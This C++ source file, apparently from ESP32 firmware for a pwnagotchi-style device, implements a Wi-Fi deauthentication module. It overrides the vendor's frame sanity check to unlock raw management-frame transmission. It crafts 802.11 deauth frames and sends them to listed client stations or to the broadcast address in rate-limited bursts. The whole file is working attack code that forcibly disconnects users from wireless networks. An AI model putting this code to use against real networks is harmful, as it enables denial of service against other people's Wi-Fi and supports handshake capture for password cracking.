#include "deauth.h"

#include <esp_wifi.h>
#include <string.h>

#include "config.h"

// The precompiled net80211 blob rejects management frames other than
// probe/beacon/action in ieee80211_raw_frame_sanity_check(), which makes
// esp_wifi_80211_tx() return ESP_ERR_INVALID_ARG (258) for deauth frames.
// Overriding the symbol with a permissive version is the standard ESP32
// deauth trick (the same one ESP32Marauder relies on). The library copy is
// a strong symbol, so platformio.ini links with --allow-multiple-definition.
extern "C" int ieee80211_raw_frame_sanity_check(int, int, int, int) {
    return 0;
}

static const uint8_t kBroadcastMac[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};

void DeauthModule::begin() {
    enabled_ = false;
    sent_ = 0;
    last_sent_ms_ = 0;
    window_start_ms_ = millis();
    window_count_ = 0;
}

bool DeauthModule::rateLimitOk() {
    const uint32_t now = millis();
    if (now - window_start_ms_ >= 60000UL) {
        window_start_ms_ = now;
        window_count_ = 0;
    }
    if (window_count_ >= PWNA_DEAUTH_MAX_PER_MIN) {
        return false;
    }
    return true;
}

bool DeauthModule::sendOne(const uint8_t bssid[6], const uint8_t station[6],
                           uint8_t reason) {
    if (bssid == nullptr || station == nullptr) {
        return false;
    }

    // 26-byte deauthentication frame. Note: IDF documents raw TX support
    // for beacon/probe/action/non-QoS data; deauth may return
    // ESP_ERR_INVALID_ARG on some cores (see docs/REVIEW.md).
    uint8_t frame[26] __attribute__((aligned(4))) = {0};
    frame[0] = 0xc0;
    frame[1] = 0x00;
    frame[2] = 0x3a;
    frame[3] = 0x01;
    memcpy(frame + 4, station, 6);  // addr1: destination
    memcpy(frame + 10, bssid, 6);   // addr2: BSSID / transmitter
    memcpy(frame + 16, bssid, 6);   // addr3: BSSID
    frame[22] = 0xf0;
    frame[23] = 0xff;
    frame[24] = reason;
    frame[25] = 0x00;

    attempts_++;
    esp_wifi_set_promiscuous(false);
    const esp_err_t err =
        esp_wifi_80211_tx(WIFI_IF_AP, frame, sizeof(frame), false);
    esp_wifi_set_promiscuous(true);
    last_error_ = static_cast<int>(err);
    last_sta_error_ = 0;
    if (err != ESP_OK) {
        return false;
    }

    const uint32_t now = millis();
    last_sent_ms_ = now;
    window_count_++;
    sent_++;
    return true;
}

bool DeauthModule::send(const uint8_t bssid[6], const uint8_t station[6],
                        uint8_t reason) {
    if (!enabled_) {
        return false;
    }
    if (!rateLimitOk()) {
        return false;
    }
    return sendOne(bssid, station, reason);
}

uint16_t DeauthModule::sendBurst(const uint8_t bssid[6],
                                  const uint8_t clients[][6],
                                  size_t client_count) {
    if (!enabled_ || bssid == nullptr) {
        return 0;
    }

    uint16_t sent = 0;

    if (client_count == 0 || clients == nullptr) {
        // Fallback: broadcast deauth.
        if (rateLimitOk() && sendOne(bssid, kBroadcastMac, PWNA_DEAUTH_REASON)) {
            sent++;
        }
        return sent;
    }

    // Send one deauth per client, up to PWNA_DEAUTH_BURST.
    const size_t limit = client_count < PWNA_DEAUTH_BURST
                             ? client_count
                             : PWNA_DEAUTH_BURST;
    for (size_t i = 0; i < limit; ++i) {
        if (!rateLimitOk()) {
            break;
        }
        if (sendOne(bssid, clients[i], PWNA_DEAUTH_REASON)) {
            sent++;
        }
    }

    return sent;
}
